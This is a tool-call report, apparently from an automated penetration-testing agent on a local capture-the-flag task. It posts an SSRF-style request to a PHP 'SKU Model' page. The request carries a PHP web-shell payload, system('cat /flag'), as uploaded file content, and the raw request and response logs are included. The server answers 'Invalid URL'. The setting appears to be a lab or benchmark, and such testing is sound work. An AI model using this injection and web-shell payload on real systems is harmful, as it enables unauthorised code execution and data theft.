# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2-5
- **Identifier**: internal_api_sku_process_uploa
- **Call ID**: 3EeXNnqL7CbfKCKfiyBkQn40A1g

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: POST
post-params: url=http%3A%2F%2F127.0.0.1%3A4455%2Fsku_process&file=test.jpg&data=%3C%3Fphp%20system(%27cat%20%2Fflag%27)%3B%20%3F%3E
redirect-times: 3
show-request: "yes"
timeout: 10
url: http://127.0.0.1:8081/sku_url.php
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:8081/sku_url.php)
[info] request packet (405 bytes):
POST /sku_url.php HTTP/1.1
Host: 127.0.0.1:8081
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 154

url=http%253A%252F%252F127.0.0.1%253A4455%252Fsku_process&file=test.jpg&data=%253C%253Fphp%2520system%28%2527cat%2520%252Fflag%2527%29%253B%2520%253F%253E
[info] remote 127.0.0.1:8081 is open
[info] dns: 167ns, connect: 218.343µs, server: 28.457337ms, total: 29.109827ms
[info] response: HTTP/1.1 200 OK (body size: 588)
[info] request packet [size:405] saved to /home/djx/yakit-projects/temp/http-request-1894843497.txt
[info] response packet [size:786] saved to /home/djx/yakit-projects/temp/http-response-2351855667.txt
[info] response packet (786 bytes):
HTTP/1.1 200 OK
Date: Thu, 04 Jun 2026 02:26:11 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 588

<!DOCTYPE html>
<html>
<head>
    <title>SKU Model</title>
</head>
<body>
    <h1>SKU Model</h1>
    
    <form method="post" action="">
        <label for="url">Enter URL:</label>
        <input type="text" id="url" name="url" value="http%3A%2F%2F127.0.0.1%3A4455%2Fsku_process" size="100">
        <input type="submit" value="Fetch SKU Model">
    </form>
    <p>Your IP address: 172.18.0.1</p>
    <p>SKU model API: 127.0.0.1:4455</p>
<p><a href="index.php">Back</a></p>
            <h2>Fetched SKU Model</h2>
        <div>
            Invalid URL
        </div>
    

</body>
</html>

``````````

## STDERR

(empty)
